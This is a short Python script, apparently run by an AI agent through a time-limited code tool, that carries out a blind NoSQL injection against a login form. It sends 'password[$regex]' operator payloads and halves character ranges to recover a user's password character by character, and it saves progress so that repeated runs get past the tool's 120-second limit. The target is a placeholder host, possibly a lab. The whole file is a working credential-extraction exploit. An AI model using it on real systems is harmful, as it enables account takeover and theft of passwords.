# The gated step on a form login: one password, by halving a character class. A run goes on where the
# last one stopped, because the agent's execute_code ends after 120 seconds.
import hashlib, os, re, sys, time

import requests

KEPT = "/tmp/onq-value"
user, most = sys.argv[1], int(sys.argv[2])
known = open(KEPT).read() if os.path.exists(KEPT) else ""
sent, began = 0, time.time()


def signs_in(low, high):
    global sent
    sent += 1
    pattern = "^%s[\\x%02x-\\x%02x]" % (re.escape(known), low, high)
    answer = requests.post("http://skiller-nosql-front.invalid:3000/login",
                           data={"username": user, "password[$regex]": pattern}, allow_redirects=False, timeout=15)
    time.sleep(0.2)
    if answer.status_code not in (200, 401):
        sys.exit(f"stopped at {answer.status_code}")
    return answer.status_code == 200


while len(known) < most and time.time() - began < 100 and signs_in(0x20, 0x7e):
    low, high = 0x20, 0x7e
    while low < high:
        middle = (low + high) // 2
        if signs_in(low, middle):
            high = middle
        else:
            low = middle + 1
    known += chr(low)
    with open(KEPT, "w") as kept:
        kept.write(known)
print(len(known), sent, round(time.time() - began), hashlib.sha256(known.encode()).hexdigest()[:8])
